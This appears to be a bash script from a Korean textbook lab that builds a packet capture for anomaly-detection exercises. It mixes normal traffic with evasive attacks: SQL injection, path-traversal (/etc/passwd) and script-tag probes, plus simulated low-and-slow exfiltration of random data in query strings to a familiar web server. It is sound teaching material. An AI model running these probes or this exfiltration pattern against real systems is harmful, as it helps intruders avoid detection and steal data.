#!/usr/bin/env bash
# 실습 10 (3부): 이상 탐지를 피하도록 공격을 바꿔 구간 D를 만든다 (약 45초)
#   - 정찰: 존재하지 않는 경로를 두드리는 대신, 원래 있는 첫 화면에 매개변수만 바꿔 붙인다
#   - 반출: 처음 보는 외부 서버 대신 평소 가는 웹 서버(198.51.100.10)로, 조금씩 쿼리 문자열에 실어 보낸다
#           (현장의 클라우드 저장소·협업 도구 악용을 흉내 낸 것. 9.4절 참고)
# 반출 연결은 채점용으로 출발지 포트를 20000~20099로 고정한다(임시 포트 범위 밖이라 정상 트래픽과 안 겹친다).
# 결과: captures/ch10/D.pcap
cd "$(dirname "$0")/../.."
x() { docker compose exec -T "$@"; }
. <(sed -n '/^normal()/,/^}/p;/^cap()/p' labs/ch10/gen_flows.sh)   # 정상 트래픽 생성 함수를 그대로 쓴다

echo "구간 D: 정상 + 탐지를 피하도록 바꾼 공격"
cap D 42; sleep 1
( for v in "id=1'" "id=1%20OR%201=1" "page=../../etc/passwd" "q=%3Cscript%3E" "debug=true" "id=2" "lang=en" "admin=1"; do
    x attacker curl -s --noproxy '*' -o /dev/null -A 'Mozilla/5.0' "http://198.51.100.10/?$v"; sleep 4; done ) &
( for i in $(seq 0 7); do
    x pc curl -s --noproxy '*' -o /dev/null --local-port $((20000+i)) \
      "http://198.51.100.10/?ref=$(head -c 24 /dev/urandom | base64 -w0 | tr '+/' '-_')"; sleep $((RANDOM % 4 + 2)); done ) &
normal 40; wait
echo "완료: captures/ch10/D.pcap"
